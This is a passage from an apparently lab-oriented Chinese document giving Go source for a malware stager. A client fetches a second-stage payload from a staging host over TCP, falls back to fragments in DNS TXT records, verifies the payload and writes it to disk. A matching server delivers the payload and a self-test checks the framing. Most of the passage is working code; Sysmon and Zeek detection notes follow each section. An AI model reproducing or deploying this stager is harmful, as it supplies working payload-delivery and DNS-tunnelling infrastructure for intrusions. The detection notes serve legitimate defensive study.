本段实现 `pullTCP`：在 `<STAGE_CONNECT_TIMEOUT_MS>` 内连接 `<STAGING_HOST>:<STAGING_PORT>`，并把同一超时设为连接读写期限，随后调用 `parseTCPFrame` 读满 4 B 总长、4 B CRC32、32 B 摘要与 `N` 字节载荷并完成两重校验。Go `net.Dialer` 内部等价于 `WSAStartup → getaddrinfo → socket → 非阻塞 connect`；失败统一返回 `*cardError`，由 `runClient` 记 `WARN tcp.failed` 后回退 DNS。

以下代码块为第 9/15 段（客户端 TCP 建连与收帧）。

```go
// TCP与DNS_stager拉取.go 第 9/15 段：客户端 TCP 优先拉取
// pullTCP：连接 <STAGING_HOST>:<STAGING_PORT>，在 <STAGE_CONNECT_TIMEOUT_MS> 内收完整帧并校验 CRC32/SHA-256。
// 等价链路：WSAStartup → getaddrinfo → socket → 非阻塞 connect（超时<STAGE_CONNECT_TIMEOUT_MS>）→ recv → closesocket。
// 失败分支：建连/读取/超时 E_NET(2)，长度非法 E_FRAME(3)，CRC32/SHA-256 不符 E_VERIFY(3)；由 runClient 回退 DNS。
func pullTCP(cfg Config, log *Logger) ([]byte, error) {
	addr := net.JoinHostPort(cfg.StagingHost, strconv.Itoa(cfg.StagingPort))
	timeout := time.Duration(cfg.StageConnectTimeoutMs) * time.Millisecond
	// 建连超时只约束 TCP 握手，底层由 net.Dialer 以非阻塞 socket + 定时器实现
	conn, err := (&net.Dialer{Timeout: timeout}).Dial("tcp", addr)
	if err != nil {
		return nil, &cardError{2, "E_NET", fmt.Sprintf("tcp connect %s failed: %v", addr, err)}
	}
	// defer 关闭连接，等价于无论成功失败都 closesocket，避免句柄泄漏
	defer conn.Close()
	// 收发共用同一超时上限，避免对端慢速发送拖住回退流程
	if err := conn.SetDeadline(time.Now().Add(timeout)); err != nil {
		return nil, &cardError{2, "E_NET", "tcp set deadline failed: " + err.Error()}
	}
	// 读 4B 总长 + 4B CRC32 + 32B 摘要 + body，并完成两重校验
	payload, err := parseTCPFrame(conn, cfg.MaxStage2Bytes)
	if err != nil {
		return nil, err
	}
	nb := len(payload)
	log.emit(logFields{level: "INFO", event: "tcp.received", rc: 0,
		msg: "TCP frame CRC32/SHA-256 verified", bytes: &nb})
	return payload, nil
}
```
条件：见卡头前提；靶场自建 staging 服务端（本程序 `--role server`）需监听在 `<STAGING_HOST>:<STAGING_PORT>`；客户端到该端口无防火墙阻断。
检测/噪声：Sysmon 3（NetworkConnect，需在配置中启用）出现指向 `<STAGING_HOST>:<STAGING_PORT>` 的 TCP 出站连接，`tcp.connected` 未实现时以 `tcp.received`/`tcp.failed` 日志配合判读；Zeek `conn.log` 记录 `proto=tcp`、`id.resp_p=<STAGING_PORT>` 与 `orig_bytes/resp_bytes`（约 8+32+N 字节应答）。

### 10. 客户端编排、文件落盘与长度输出

本段实现 `writeStage2` 与 `runClient`：`writeStage2` 校验 `<STAGE2_PATH>` 后按 0700 创建父目录、以 0600 写出已校验载荷；`runClient` 先走 TCP，失败记 `WARN tcp.failed` 后回退 DNS，两通道均失败记 `ERROR stage2.failed` 并返回 DNS 错误类别，成功写文件、记 `stage2.received` 并在 `stdout` 输出写入字节数与所用通道。

以下代码块为第 10/15 段（客户端编排与文件写出）。

```go
// TCP与DNS_stager拉取.go 第 10/15 段：客户端编排、文件落盘与长度输出
// writeStage2：校验并写出 <STAGE2_PATH>；必要时创建父目录（0700），文件权限 0600。
// 失败分支：路径非法或创建/写失败（非权限）E_ARG(1)，权限拒绝 E_PERM(4)。
func writeStage2(path string, payload []byte) error {
	if !validStage2Path(path) {
		return &cardError{1, "E_ARG", "invalid <STAGE2_PATH>"}
	}
	dir := filepath.Dir(path)
	// 相对路径位于当前目录时无需创建父目录
	if dir != "." && dir != "" {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			if os.IsPermission(err) {
				return &cardError{4, "E_PERM", "stage2 directory create denied"}
			}
			return &cardError{1, "E_ARG", "stage2 directory create failed: " + err.Error()}
		}
	}
	// 只在完整校验通过后一次性写出，避免留下半截文件
	if err := os.WriteFile(path, payload, 0o600); err != nil {
		if os.IsPermission(err) {
			return &cardError{4, "E_PERM", "stage2 write denied"}
		}
		return &cardError{1, "E_ARG", "stage2 write failed: " + err.Error()}
	}
	return nil
}

// runClient：TCP 优先拉取，失败记录 WARN 后回退 DNS；两通道均失败记 ERROR 并返回 DNS 错误类。
// 成功时写出 <STAGE2_PATH>、记录 stage2.received 并在 stdout 输出写入长度（字节数）。
func runClient(cfg Config, log *Logger) error {
	var payload []byte
	used := ""
	// 第一步：TCP 拉取；任何错误都只降级不回退退出，由 tcp.failed 日志保留原因
	p, tcpErr := pullTCP(cfg, log)
	if tcpErr == nil {
		payload, used = p, "tcp"
	} else {
		ce, _ := tcpErr.(*cardError)
		log.emit(logFields{level: "WARN", event: "tcp.failed", rc: ce.code,
			msg: "TCP staging failed; fallback to DNS TXT", errStr: ce.Error()})
	}
	// 第二步：TCP 失败时走 DNS 回退；失败即两通道均不可用，退出码取 DNS 通道失败类别
	if payload == nil {
		p, err := pullDNS(cfg, log)
		if err != nil {
			ce, ok := err.(*cardError)
			if !ok {
				ce = &cardError{2, "E_INTERNAL", err.Error()}
			}
			log.emit(logFields{level: "ERROR", event: "stage2.failed", rc: ce.code,
				msg: "both TCP and DNS staging channels failed", errStr: ce.Error()})
			return ce
		}
		payload, used = p, "dns"
	}
	// 第三步：写入 <STAGE2_PATH>；写失败不输出成功长度
	if err := writeStage2(cfg.Stage2Path, payload); err != nil {
		ce, ok := err.(*cardError)
		if !ok {
			ce = &cardError{1, "E_ARG", err.Error()}
		}
		log.emit(logFields{level: "ERROR", event: "stage2.write_failed", rc: ce.code,
			msg: "stage2 write failed", errStr: ce.Error()})
		return ce
	}
	// 成功：记入日志并在 stdout 返回长度（字节数）与所用通道
	nb := len(payload)
	log.emit(logFields{level: "INFO", event: "stage2.received", rc: 0,
		msg: fmt.Sprintf("stage2 pulled via %s and written to <STAGE2_PATH>", used), bytes: &nb})
	fmt.Printf("stage2 bytes written: %d via %s\n", len(payload), used)
	return nil
}
```
条件：见卡头前提；客户端对 `<STAGE2_PATH>` 的父目录与目标文件有写权限；测试结束后删除写出的文件与临时目录。
检测/噪声：写入 `<STAGE2_PATH>` 时若启用 Sysmon 11（FileCreate）或 Linux `auditd`，可见 `stager` 进程创建目标文件（大小等于拉取长度、权限 0600）；`stage2.received`/`stage2.failed`/`stage2.write_failed` 为程序自产日志；失败路径不残留目标文件。

### 11. DNS 名称、查询构造与服务端查询名解析

本段实现服务端与自检共用的 DNS 名称编解码（拒绝压缩指针）和 TXT 查询构造（含 `id`、`RD=1`、`QDCOUNT=1`、`QTYPE=16`、`QCLASS=1`），以及服务端把查询名解析为 `<seq>` 的 `parseStagingQName`：只接受后缀严格属于 `<STAGE_ZONE>` 且主标签为 `s<十进制>` 的查询名，其余返回错误由应答层回 `NXDOMAIN`。

以下代码块为第 11/15 段（DNS 名称与查询报文编解码）。

```go
// TCP与DNS_stager拉取.go 第 11/15 段：DNS 名称、查询构造与服务端查询名解析
// encodeDNSName：把点分域名编码为不压缩的 DNS QNAME（长度前缀标签 + 结尾 0）；空名、超长标签或 >255 字节返回 E_VERIFY。
func encodeDNSName(name string) ([]byte, error) {
	n := strings.TrimSuffix(strings.TrimSpace(name), ".")
	if n == "" {
		return nil, &cardError{3, "E_VERIFY", "empty DNS name"}
	}
	out := make([]byte, 0, len(n)+2)
	for _, label := range strings.Split(n, ".") {
		if len(label) < 1 || len(label) > 63 {
			return nil, &cardError{3, "E_VERIFY", "DNS label length invalid"}
		}
		// 每个标签先写 1 字节长度再写标签字节，符合 RFC 1035 §3.1
		out = append(out, byte(len(label)))
		out = append(out, label...)
	}
	// 根标签 0 结束；编码后总长不得超过 255 字节
	out = append(out, 0)
	if len(out) > 255 {
		return nil, &cardError{3, "E_VERIFY", "DNS name exceeds 255 bytes"}
	}
	return out, nil
}

// decodeDNSName：从 msg[off] 起解码不压缩域名并返回小写点分名与新偏移；截断、压缩指针或越界返回 error。
func decodeDNSName(msg []byte, off int) (string, int, error) {
	if off < 0 || off >= len(msg) {
		return "", off, errors.New("name offset out of range")
	}
	labels := make([]string, 0, 4)
	total := 0
	for {
		if off >= len(msg) {
			return "", off, errors.New("truncated name")
		}
		l := int(msg[off])
		off++
		if l == 0 {
			break // 根标签结束
		}
		// 查询报文不使用压缩指针；遇到 0xC0 直接拒绝，避免指针循环或越界读
		if l&0xC0 != 0 {
			return "", off, errors.New("compressed name unsupported")
		}
		if off+l > len(msg) {
			return "", off, errors.New("label out of range")
		}
		// 累计编码后名称长度不得超过 255 字节
		total += l + 1
		if total > 255 {
			return "", off, errors.New("name exceeds 255 bytes")
		}
		labels = append(labels, strings.ToLower(string(msg[off:off+l])))
		off += l
	}
	return strings.Join(labels, "."), off, nil
}

// buildDNSQueryTXT：构造标准查询报文（ID、RD=1、QDCOUNT=1、QNAME、QTYPE=TXT、QCLASS=IN），供自检与抓包对照。
func buildDNSQueryTXT(id uint16, qname string) ([]byte, error) {
	qn, err := encodeDNSName(qname)
	if err != nil {
		return nil, err
	}
	msg := make([]byte, dnsHeaderBytes, dnsHeaderBytes+len(qn)+4)
	binary.BigEndian.PutUint16(msg[0:2], id)     // 事务 ID，服务端原样回填
	binary.BigEndian.PutUint16(msg[2:4], 0x0100) // RD=1，请求递归（权威服务端不使用该位）
	binary.BigEndian.PutUint16(msg[4:6], 1)      // QDCOUNT=1
	msg = append(msg, qn...)
	// 问题尾部：QTYPE=16（TXT）与 QCLASS=1（IN）
	tail := make([]byte, 4)
	binary.BigEndian.PutUint16(tail[0:2], dnsTypeTXT)
	binary.BigEndian.PutUint16(tail[2:4], dnsClassIN)
	msg = append(msg, tail...)
	return msg, nil
}

// parseStagingQName：解析 <seq>.<STAGE_ZONE> 左侧的 s<seq> 标签；仅接受十进制 seq 且后缀严格属于 stage zone。
func parseStagingQName(qname, zone string) (int, error) {
	n := strings.ToLower(strings.TrimSuffix(qname, "."))
	z := strings.ToLower(strings.TrimSuffix(zone, "."))
	suffix := "." + z
	// 不在自建权威域后缀内的名字一律视为未知子域
	if !strings.HasSuffix(n, suffix) {
		return 0, errors.New("out of stage zone")
	}
	label := strings.TrimSuffix(n, suffix)
	// 标签形如 s0、s12，限定 1–6 位十进制以免整数溢出
	if len(label) < 2 || len(label) > 7 || label[0] != 's' {
		return 0, errors.New("expected s<seq> label")
	}
	digits := label[1:]
	for i := 0; i < len(digits); i++ {
		if digits[i] < '0' || digits[i] > '9' {
			return 0, errors.New("seq not decimal")
		}
	}
	seq, err := strconv.Atoi(digits)
	if err != nil || seq < 0 {
		return 0, errors.New("invalid seq")
	}
	return seq, nil
}
```
条件：见卡头前提；`<STAGE_ZONE>` 已通过小写 FQDN 校验；查询名总长受 DNS 协议 255 字节约束，`s<seq>.<STAGE_ZONE>` 在本卡默认域下远短于上限。
检测/噪声：无独立网络行为，随主流程（服务端 `serveDNS`、`--selftest`）触发；`parseStagingQName` 拒绝的名字在应答层回 `NXDOMAIN`，对应 `server.dns.nxdomain` 日志与 Zeek `dns.log` 的 `rcode_name=NXDOMAIN`。

### 12. 服务端 DNS 查询处理与 TXT 应答构造

本段实现 `handleDNSQuery`：校验 12 字节 DNS 头（`QR=0`、`QDCOUNT=1`）、解码单问题区的查询名与 `QTYPE/QCLASS`，按 `s<seq>.<STAGE_ZONE>` 命中返回带固定 TTL 60 的单条 TXT 应答（`NAME` 用 `0xC00C` 指回问题区、`RDLENGTH=1+len(fragment)`），未知子域或 seq 越界回 `NXDOMAIN`，非 TXT 或非 IN 回 `NOTIMP`；应答标志固定 `QR=1`、`AA=1`、复制请求 `RD`、`RA=0`，不附加 SOA/OPT。

以下代码块为第 12/15 段（权威应答构造）。

```go
// TCP与DNS_stager拉取.go 第 12/15 段：服务端 DNS 查询处理与 TXT 应答构造
// handleDNSQuery：校验单问题查询并构造权威应答；返回应答报文、RCODE 与命中 seq（未命中为 -1）。
// 未知 s<seq>.<STAGE_ZONE> 回 NXDOMAIN；非 TXT/IN 回 NOTIMP；应答固定 TTL=60 秒、AA=1、RA=0。
func handleDNSQuery(req []byte, zone string, frags []string) ([]byte, int, int, error) {
	if len(req) < dnsHeaderBytes {
		return nil, 0, -1, errors.New("short DNS query")
	}
	id := binary.BigEndian.Uint16(req[0:2])
	reqFlags := binary.BigEndian.Uint16(req[2:4])
	// QR=1 是应答而非查询，直接丢弃
	if reqFlags&0x8000 != 0 {
		return nil, 0, -1, errors.New("packet is a response, not a query")
	}
	// 只处理单问题查询，避免多问题拼装放大应答
	if binary.BigEndian.Uint16(req[4:6]) != 1 {
		return nil, 0, -1, errors.New("exactly one question required")
	}
	qname, off, err := decodeDNSName(req, dnsHeaderBytes)
	if err != nil {
		return nil, 0, -1, err
	}
	if off+4 > len(req) {
		return nil, 0, -1, errors.New("truncated question")
	}
	qtype := binary.BigEndian.Uint16(req[off : off+2])
	qclass := binary.BigEndian.Uint16(req[off+2 : off+4])
	qEnd := off + 4 // 问题区结束偏移，回显时原样复制
	// 默认分支状态：rcode 与空应答区；只有命中有效 TXT 查询才写入 answer
	rcode := dnsRcodeNoError
	seq := -1
	var answer []byte
	seqNum, nameErr := parseStagingQName(qname, zone)
	if nameErr != nil || seqNum < 0 || seqNum >= len(frags) {
		// 越权域、非法 seq 或超出分片范围的 seq 统一回 NXDOMAIN
		rcode = dnsRcodeNameError
	} else if qtype != dnsTypeTXT || qclass != dnsClassIN {
		// 仅服务 IN TXT；其他类型或类别回 NOTIMP 且不带答案
		rcode = dnsRcodeNotImplemented
	} else {
		seq = seqNum
		frag := frags[seq]
		// 单 character-string 上限 255；正常构造时已保证
		if len(frag) > fragmentMaxLen {
			return nil, 0, -1, errors.New("fragment exceeds 255 bytes")
		}
		// RR：NAME 用 0xC00C 压缩指针指回问题区 qname，TYPE=TXT，CLASS=IN，TTL=60，RDLENGTH=1+len(frag)
		answer = make([]byte, 0, 12+len(frag))
		answer = append(answer, 0xC0, 0x0C)
		rr := make([]byte, 10)
		binary.BigEndian.PutUint16(rr[0:2], dnsTypeTXT)
		binary.BigEndian.PutUint16(rr[2:4], dnsClassIN)
		binary.BigEndian.PutUint32(rr[4:8], dnsTTL)
		binary.BigEndian.PutUint16(rr[8:10], uint16(1+len(frag)))
		answer = append(answer, rr...)
		// RDATA：1 字节长度前缀 + 分片串字节
		answer = append(answer, byte(len(frag)))
		answer = append(answer, frag...)
	}
	// 应答标志：QR=1、AA=1、复制请求 RD、RA=0，低 4 位写 RCODE
	flags := uint16(0x8400) | (reqFlags & 0x0100) | uint16(rcode)
	ancount := uint16(0)
	if len(answer) > 0 {
		ancount = 1
	}
	resp := make([]byte, dnsHeaderBytes, dnsHeaderBytes+(qEnd-dnsHeaderBytes)+len(answer))
	binary.BigEndian.PutUint16(resp[0:2], id)
	binary.BigEndian.PutUint16(resp[2:4], flags)
	binary.BigEndian.PutUint16(resp[4:6], 1) // QDCOUNT=1，回显问题
	binary.BigEndian.PutUint16(resp[6:8], ancount)
	// NSCOUNT 与 ARCOUNT 保持 0；原样复制请求问题区，保证解析器能按事务 ID 与问题名匹配
	resp = append(resp, req[dnsHeaderBytes:qEnd]...)
	resp = append(resp, answer...)
	return resp, rcode, seq, nil
}
```
条件：见卡头前提；应答长度约 280–290 字节（小于 512 字节 UDP 基线），无需 `TC` 截断，也不处理 EDNS0 OPT；分片串长度在服务端启动时由 `encodeFragment` 保证 ≤255 字节。
检测/噪声：无独立网络行为，随主流程（服务端 `serveDNS`、`--selftest`）触发；应答在包捕获与 Zeek `dns.log` 中呈现 `qtype_name=TXT`、`TTLs=60`、`answers` 为单条 `k=...` 分片串（含 `cskf|` 前缀）与 `rcode_name=NOERROR`/`NXDOMAIN`。

### 13. 服务端 TCP/UDP 监听、请求处理与优雅关停

本段实现服务端编排：`readStageSource` 从 `<STAGE2_PATH>` 只读源载荷并校验 1 字节–`<MAX_STAGE2_BYTES>`；`serveTCP` 在 `net.Listen("tcp", <STAGING_HOST>:<STAGING_PORT>)` 上接受连接，每连接写一帧「长度+CRC32+SHA-256+body」后关闭；`serveDNS` 在 UDP 53 上循环读查询并按 seq 回 TXT 分片、对未知名回 `NXDOMAIN`；`runServer` 同时启动两侧，任一绑定失败即关闭另一侧，等待 SIGINT/SIGTERM 或监听错误后关闭两侧并退出。

以下代码块为第 13/15 段（服务端监听循环与编排）。

```go
// TCP与DNS_stager拉取.go 第 13/15 段：服务端 TCP/UDP 监听、请求处理与优雅关停
// readStageSource：从 <STAGE2_PATH> 只读服务端源载荷；不存在、空或超限返回 E_ARG(1)，权限拒绝 E_PERM(4)。
func readStageSource(path string, maxBytes int) ([]byte, error) {
	if !validStage2Path(path) {
		return nil, &cardError{1, "E_ARG", "invalid <STAGE2_PATH>"}
	}
	data, err := os.ReadFile(path)
	if err != nil {
		if os.IsPermission(err) || errors.Is(err, syscall.EACCES) {
			return nil, &cardError{4, "E_PERM", "stage2 source read denied"}
		}
		return nil, &cardError{1, "E_ARG", "stage2 source unavailable: " + err.Error()}
	}
	// 源载荷长度必须落在 1..<MAX_STAGE2_BYTES>，避免空文件或超限内容被切分发送
	if len(data) < 1 || len(data) > maxBytes {
		return nil, &cardError{1, "E_ARG", fmt.Sprintf("stage2 source size %d out of 1..%d", len(data), maxBytes)}
	}
	return data, nil
}

// serveTCP：接受 TCP 连接并在每个连接上写一帧（4B 总长+4B CRC32+32B SHA-256+body），写后关闭连接。
// 监听关闭视为正常退出；其他 Accept 错误经 errCh 上报。每个连接独立 goroutine，写超时 5 秒。
func serveTCP(ln net.Listener, frame []byte, log *Logger, errCh chan<- error) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			if errors.Is(err, net.ErrClosed) {
				return // 主动关停监听，正常退出循环
			}
			errCh <- &cardError{2, "E_NET", "tcp accept failed: " + err.Error()}
			return
		}
		// 每连接一个 goroutine：写完整帧后立即关闭，对应「每连接写长度+CRC32+body」
		go func(c net.Conn) {
			defer c.Close()
			remote := c.RemoteAddr().String()
			log.emit(logFields{level: "INFO", event: "server.tcp.conn", rc: 0,
				msg: "TCP client connected", remote: remote})
			_ = c.SetWriteDeadline(time.Now().Add(5 * time.Second))
			if _, werr := c.Write(frame); werr != nil {
				log.emit(logFields{level: "WARN", event: "server.tcp.error", rc: 2,
					msg: "TCP frame write failed", errStr: "E_NET: " + werr.Error(), remote: remote})
				return
			}
			nb := len(frame)
			log.emit(logFields{level: "INFO", event: "server.tcp.send", rc: 0,
				msg: "TCP frame sent: length+CRC32+SHA-256+body", remote: remote, bytes: &nb})
		}(conn)
	}
}

// serveDNS：在 UDP 53 上循环读查询报文，按 s<seq>.<STAGE_ZONE> 回 TXT 分片或错误 RCODE。
// 监听关闭视为正常退出；单次应答约 290 字节（<512 字节 UDP 基线），不需要 TC 截断。
func serveDNS(pc net.PacketConn, zone string, frags []string, log *Logger, errCh chan<- error) {
	buf := make([]byte, 512)
	for {
		n, addr, err := pc.ReadFrom(buf)
		if err != nil {
			if errors.Is(err, net.ErrClosed) {
				return // 主动关闭 UDP 套接字，正常退出循环
			}
			errCh <- &cardError{2, "E_NET", "udp dns read failed: " + err.Error()}
			return
		}
		remote := addr.String()
		resp, rcode, seq, herr := handleDNSQuery(buf[:n], zone, frags)
		if herr != nil {
			log.emit(logFields{level: "WARN", event: "server.dns.error", rc: 3,
				msg: "DNS query rejected", errStr: "E_FRAME: " + herr.Error(), remote: remote})
			continue
		}
		if _, werr := pc.WriteTo(resp, addr); werr != nil {
			log.emit(logFields{level: "WARN", event: "server.dns.write", rc: 2,
				msg: "DNS response write failed", errStr: "E_NET: " + werr.Error(), remote: remote})
			continue
		}
		nb := len(resp)
		// 按 RCODE 区分日志事件，便于与 Zeek dns.log 的 rcode_name 对齐
		switch rcode {
		case dnsRcodeNoError:
			log.emit(logFields{level: "INFO", event: "server.dns.txt", rc: 0,
				msg: fmt.Sprintf("TXT fragment served: seq=%d", seq), remote: remote, bytes: &nb})
		case dnsRcodeNameError:
			log.emit(logFields{level: "WARN", event: "server.dns.nxdomain", rc: 1,
				msg: "unknown s<seq>.<STAGE_ZONE>; NXDOMAIN returned", errStr: "E_NOT_FOUND: out of stage zone or seq range", remote: remote})
		default:
			log.emit(logFields{level: "WARN", event: "server.dns.rejected", rc: 1,
				msg: fmt.Sprintf("query not supported; rcode=%d returned", rcode), errStr: "E_TYPE: only IN TXT is served", remote: remote})
		}
	}
}

// mapBindErr：把监听绑定/服务错误映射为 D02 退出码；权限拒绝归 E_PERM(4)，其余归 E_NET(2)。
func mapBindErr(err error, what string) error {
	if errors.Is(err, syscall.EACCES) || errors.Is(err, os.ErrPermission) ||
		strings.Contains(strings.ToLower(err.Error()), "permission denied") {
		return &cardError{4, "E_PERM", what + " denied (port 53 needs root/CAP_NET_BIND_SERVICE on Linux)"}
	}
	return &cardError{2, "E_NET", what + " failed: " + err.Error()}
}

// runServer：读取 <STAGE2_PATH> 源载荷并构造 TCP 帧与 TXT 分片，同时启动 TCP <STAGING_PORT> 与 UDP 53。
// 任一方绑定失败立即关闭另一侧；收到 SIGINT/SIGTERM 或监听错误时关闭双方并返回错误（正常关停返回 nil）。
func runServer(cfg Config, log *Logger) error {
	payload, err := readStageSource(cfg.Stage2Path, cfg.MaxStage2Bytes)
	if err != nil {
		return err
	}
	// 启动前一次性构造分片与 TCP 帧，运行期只读共享，避免每连接重复编码
	meta, frags, err := buildFragments(payload, cfg.MaxStage2Bytes)
	if err != nil {
		return err
	}
	frame, err := encodeTCPFrame(payload, cfg.MaxStage2Bytes)
	if err != nil {
		return err
	}
	// TCP 监听在 <STAGING_HOST>:<STAGING_PORT>；失败直接返回映射后的错误
	tcpAddr := net.JoinHostPort(cfg.StagingHost, strconv.Itoa(cfg.StagingPort))
	ln, err := net.Listen("tcp", tcpAddr)
	if err != nil {
		return mapBindErr(err, "TCP listen "+tcpAddr)
	}
	// UDP 53 按清单固定；绑定失败时先关闭已打开的 TCP 监听，避免半开服务
	dnsAddr := net.JoinHostPort(cfg.StagingHost, strconv.Itoa(dnsPort))
	pc, err := net.ListenPacket("udp", dnsAddr)
	if err != nil {
		_ = ln.Close()
		return mapBindErr(err, "UDP DNS bind "+dnsAddr)
	}
	// 两个循环共用 errCh，容量 2 容纳双方同时报错
	errCh := make(chan error, 2)
	go serveTCP(ln, frame, log, errCh)
	go serveDNS(pc, cfg.StageZone, frags, log, errCh)
	nb := len(payload)
	log.emit(logFields{level: "INFO", event: "server.start", rc: 0,
		msg: fmt.Sprintf("staging servers listening: tcp=%s udp=%s zone=%s chunks=%d", tcpAddr, dnsAddr, cfg.StageZone, meta.TotalChunks), bytes: &nb})
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)
	defer signal.Stop(sigCh)
	// 等待关停信号或任一侧监听错误；随后关闭两个监听，唤醒阻塞中的 Accept/ReadFrom
	var runErr error
	select {
	case <-sigCh:
	case runErr = <-errCh:
	}
	_ = ln.Close()
	_ = pc.Close()
	log.emit(logFields{level: "INFO", event: "server.stop", rc: 0, msg: "staging servers stopped"})
	return runErr
}
```
条件：见卡头前提；服务端 <STAGE2_PATH> 为只读源载荷文件（1 字节–<MAX_STAGE2_BYTES>）；TCP <STAGING_PORT> 未被占用；UDP 53 需权限（Linux 非特权靶场可用 root/`CAP_NET_BIND_SERVICE` 或隔离网络命名空间）。
检测/噪声：Sysmon 1（ProcessCreate）可见 `--role server` 进程；客户端连接触发 Sysmon 3（NetworkConnect，方向为客户端发起）与 Zeek `conn.log` 的 `proto=tcp`/`id.resp_p=<STAGING_PORT>` 及 `proto=udp`/`id.resp_p=53`；DNS 查询逐条触发 Zeek `dns.log`；`server.start`、`server.tcp.conn`、`server.tcp.send`、`server.dns.txt`、`server.dns.nxdomain`、`server.stop` 为程序自产日志。

### 14. 离线自检与 TXT 应答提取

本段实现 `--selftest`：在不绑定端口、不发包、不写 `<STAGE2_PATH>` 的前提下，验证 TCP 帧正反例（往返、篡改 body 的 CRC32 拒绝、仅改载荷的 SHA-256 拒绝、声明长度超限拒绝）、DNS 分片 base32 往返与缺片拒绝、TXT 查询/应答报文往返（含 `NXDOMAIN` 反例）；`extractFirstTXT` 从服务端应答中提取首个 TXT character-string，仅用于自检判读。

以下代码块为第 14/15 段（离线自检与应答提取）。

```go
// TCP与DNS_stager拉取.go 第 14/15 段：离线自检与 TXT 应答提取
// extractFirstTXT：从 handleDNSQuery 生成的应答里跳过问题区与答案名，取出首个 TXT 的单个 character-string。
func extractFirstTXT(resp []byte) (string, error) {
	if len(resp) < dnsHeaderBytes {
		return "", errors.New("short DNS response")
	}
	if binary.BigEndian.Uint16(resp[6:8]) != 1 {
		return "", errors.New("expected one answer")
	}
	_, off, err := decodeDNSName(resp, dnsHeaderBytes)
	if err != nil {
		return "", err
	}
	off += 4 // 跳过问题区 QTYPE 与 QCLASS
	if off+2 > len(resp) {
		return "", errors.New("truncated answer name")
	}
	// 本卡应答答案名固定为 0xC0 0x0C 压缩指针；若出现非指针则按完整名跳过
	if resp[off]&0xC0 == 0xC0 {
		off += 2
	} else {
		_, off, err = decodeDNSName(resp, off)
		if err != nil {
			return "", err
		}
	}
	// RR 固定字段 10 字节：TYPE(2)+CLASS(2)+TTL(4)+RDLENGTH(2)
	if off+10 > len(resp) {
		return "", errors.New("truncated answer header")
	}
	if binary.BigEndian.Uint16(resp[off:off+2]) != dnsTypeTXT {
		return "", errors.New("answer is not TXT")
	}
	rdlen := int(binary.BigEndian.Uint16(resp[off+8 : off+10]))
	off += 10
	if rdlen < 1 || off+rdlen > len(resp) {
		return "", errors.New("bad TXT RDLENGTH")
	}
	l := int(resp[off])
	if l+1 != rdlen {
		return "", errors.New("expected single character-string")
	}
	return string(resp[off+1 : off+1+l]), nil
}

// runSelftest：只读核对 TCP 帧往返、CRC/SHA 失败分支、DNS 分片往返、DNS 报文构造/解析与缺片拒绝。
// 不绑定端口、不发网络包、不写 <STAGE2_PATH>；失败返回 *cardError(3)，成功记 selftest.ok 并打印 no_bind=1。
func runSelftest(cfg Config, log *Logger) error {
	// 构造确定性演示字节；上限很小时按配置截短但仍保留至少 1 字节与 1 个分片
	size := 300
	if cfg.MaxStage2Bytes < size {
		size = cfg.MaxStage2Bytes
	}
	payload := make([]byte, size)
	for i := range payload {
		payload[i] = byte((i*31 + 7) & 0xff)
	}
	// 1) TCP 帧往返：编码后解析应逐字节还原
	frame, err := encodeTCPFrame(payload, cfg.MaxStage2Bytes)
	if err != nil {
		return err
	}
	got, err := parseTCPFrame(bytes.NewReader(frame), cfg.MaxStage2Bytes)
	if err != nil || !bytes.Equal(got, payload) {
		return &cardError{3, "E_VERIFY", "TCP frame round-trip mismatch"}
	}
	// 2) 篡改 body 任一字节应被 CRC32 拒绝
	badCRC := append([]byte(nil), frame...)
	badCRC[tcpHeaderBytes+digestBytes] ^= 0x5A
	if _, err := parseTCPFrame(bytes.NewReader(badCRC), cfg.MaxStage2Bytes); err == nil {
		return &cardError{3, "E_VERIFY", "tampered TCP frame accepted"}
	}
	// 3) 只改载荷并重算 CRC32 应被 SHA-256 拒绝
	badSHA := append([]byte(nil), frame...)
	badSHA[tcpHeaderBytes+digestBytes] ^= 0x5A
	binary.BigEndian.PutUint32(badSHA[4:8], crc32.ChecksumIEEE(badSHA[tcpHeaderBytes:]))
	if _, err := parseTCPFrame(bytes.NewReader(badSHA), cfg.MaxStage2Bytes); err == nil {
		return &cardError{3, "E_VERIFY", "SHA-256 mismatch accepted"}
	}
	// 4) 声明长度改为 max+1 应被 E_FRAME 拒绝且不分配 body
	badLen := append([]byte(nil), frame...)
	binary.BigEndian.PutUint32(badLen[0:4], uint32(cfg.MaxStage2Bytes+1))
	if _, err := parseTCPFrame(bytes.NewReader(badLen), cfg.MaxStage2Bytes); err == nil {
		return &cardError{3, "E_VERIFY", "oversize length accepted"}
	}
	// 5) DNS 分片往返：所有分片 ≤255 字节且解码重拼与原文一致
	meta, frags, err := buildFragments(payload, cfg.MaxStage2Bytes)
	if err != nil {
		return err
	}
	chunks := make(map[int][]byte)
	for seq, f := range frags {
		if len(f) > fragmentMaxLen {
			return &cardError{3, "E_VERIFY", "fragment exceeds 255 bytes"}
		}
		m, data, err := parseFragment(f, seq, cfg.MaxStage2Bytes)
		if err != nil {
			return err
		}
		if m != meta {
			return &cardError{3, "E_VERIFY", "fragment metadata mismatch"}
		}
		chunks[seq] = data
	}
	rebuilt, err := assembleStage(meta, chunks, cfg.MaxStage2Bytes)
	if err != nil || !bytes.Equal(rebuilt, payload) {
		return &cardError{3, "E_VERIFY", "DNS fragment round-trip mismatch"}
	}
	// 6) 缺片时 assembleStage 必须失败，验证「缺片重查仍缺则上报」的下游判断
	delete(chunks, 0)
	if _, err := assembleStage(meta, chunks, cfg.MaxStage2Bytes); err == nil {
		return &cardError{3, "E_VERIFY", "missing fragment accepted"}
	}
	// 7) DNS 报文往返：查询 s<probe>.<zone> 应得 NOERROR 且 TXT 内容等于对应分片串
	probe := 1
	if probe >= len(frags) {
		probe = 0
	}
	qname := fmt.Sprintf("s%d.%s", probe, cfg.StageZone)
	query, err := buildDNSQueryTXT(0x1234, qname)
	if err != nil {
		return err
	}
	resp, rcode, seq, err := handleDNSQuery(query, cfg.StageZone, frags)
	if err != nil || rcode != dnsRcodeNoError || seq != probe {
		return &cardError{3, "E_VERIFY", "DNS TXT response build failed"}
	}
	txt, err := extractFirstTXT(resp)
	if err != nil || txt != frags[probe] {
		return &cardError{3, "E_VERIFY", "DNS TXT answer mismatch"}
	}
	// 8) 未知 seq 应回 NXDOMAIN，确保越界查询不会被应答
